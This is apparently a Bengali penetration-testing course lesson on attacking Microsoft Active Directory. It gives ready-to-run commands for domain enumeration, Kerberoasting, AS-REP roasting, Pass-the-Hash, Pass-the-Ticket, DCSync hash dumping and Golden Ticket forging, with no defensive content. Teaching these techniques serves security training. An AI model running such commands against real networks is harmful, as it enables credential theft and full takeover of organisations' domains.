# ক্লাস ৩২: Active Directory Attacks — এন্টারপ্রাইজ হ্যাকিং 🏢

## 📌 এই ক্লাসে যা শিখবেন

- Active Directory কী ও কিভাবে কাজ করে
- AD Enumeration
- Kerberoasting ও AS-REP Roasting
- Pass-the-Hash ও Pass-the-Ticket
- DCSync ও Golden/Silver Ticket

---

## ১. Active Directory কী?

Microsoft এর ডিরেক্টরি সার্ভিস — এন্টারপ্রাইজ নেটওয়ার্কের **Central Management System**। ৯৫%+ বড় কোম্পানি AD ব্যবহার করে।

```
AD Components:
├── Domain Controller (DC) → AD এর মূল সার্ভার
├── Domain → কোম্পানির নেটওয়ার্ক (corp.local)
├── Forest → ডোমেইনের গ্রুপ
├── Users → ইউজার অ্যাকাউন্ট
├── Groups → ইউজার গ্রুপ (Domain Admins)
├── Computers → ডোমেইন-joined কম্পিউটার
├── GPO → Group Policy Objects (পলিসি)
├── Kerberos → Authentication প্রোটোকল
└── LDAP → Directory access প্রোটোকল
```

---

## ২. AD Enumeration

```bash
# BloodHound (⭐ সবচেয়ে গুরুত্বপূর্ণ AD টুল!)
# সম্পূর্ণ AD ম্যাপ করে, attack paths দেখায়

# SharpHound (Data collector)
.\SharpHound.exe -c all
# JSON ফাইল → BloodHound GUI তে import

# PowerView (PowerShell)
Import-Module .\PowerView.ps1
Get-Domain
Get-DomainUser
Get-DomainGroup -Identity "Domain Admins"
Get-DomainComputer
Find-LocalAdminAccess
Get-DomainGPO
```

```bash
# Linux থেকে (Impacket)
# Users enumeration
crackmapexec smb DC_IP -u user -p pass --users

# Shares
crackmapexec smb DC_IP -u user -p pass --shares

# LDAP enumeration
ldapsearch -x -H ldap://DC_IP -D "user@domain.local" -w password -b "DC=domain,DC=local"
```

---

## ৩. Kerberos Attacks

### Kerberoasting

```bash
# SPN যুক্ত সার্ভিস অ্যাকাউন্টের TGS ticket পান → অফলাইনে ক্র্যাক

# Impacket
GetUserSPNs.py domain.local/user:password -dc-ip DC_IP -request

# Hashcat দিয়ে ক্র্যাক
hashcat -m 13100 kerberoast_hashes.txt /usr/share/wordlists/rockyou.txt
```

### AS-REP Roasting

```bash
# Pre-auth disabled অ্যাকাউন্ট → password ছাড়া hash পান

GetNPUsers.py domain.local/ -dc-ip DC_IP -usersfile users.txt -no-pass

# Hashcat
hashcat -m 18200 asrep_hashes.txt wordlist.txt
```

---

## ৪. Lateral Movement

### Pass-the-Hash (PtH)

```bash
# NTLM hash দিয়ে login (password ছাড়া)
crackmapexec smb 192.168.1.0/24 -u Administrator -H aad3b435b51404eeaad3b435b51404ee:hash

# PsExec
psexec.py domain.local/admin@target -hashes :NTLM_HASH

# Evil-WinRM
evil-winrm -i target -u admin -H NTLM_HASH
```

### Pass-the-Ticket (PtT)

```bash
# Kerberos ticket ব্যবহার করে login
export KRB5CCNAME=ticket.ccache
psexec.py domain.local/admin@target -k -no-pass
```

---

## ৫. Domain Dominance

### DCSync (Domain Controller থেকে সব hash!)

```bash
# Domain Admin পেলে:
secretsdump.py domain.local/admin:password@DC_IP

# Mimikatz
lsadump::dcsync /domain:corp.local /user:krbtgt
```

### Golden Ticket (সম্পূর্ণ Domain Control!)

```bash
# krbtgt hash পেলে → যেকোনো user হিসেবে ticket তৈরি
# Mimikatz
kerberos::golden /user:Administrator /domain:corp.local /sid:S-1-5-21-... /krbtgt:HASH /ptt

# Impacket
ticketer.py -nthash KRBTGT_HASH -domain-sid S-1-5-21-... -domain corp.local Administrator
```

---

## ✅ চেকলিস্ট

- [ ] AD কনসেপ্ট ও কম্পোনেন্ট বুঝি
- [ ] BloodHound ব্যবহার করতে পারি
- [ ] Kerberoasting ও AS-REP Roasting পারি
- [ ] Pass-the-Hash বুঝি
- [ ] DCSync ও Golden Ticket কনসেপ্ট জানি

---

[⬅️ আগের ক্লাস](class-31.md) | [➡️ পরবর্তী ক্লাস: ক্লাস ৩৩ — Post-Exploitation ও Persistence](class-33.md)
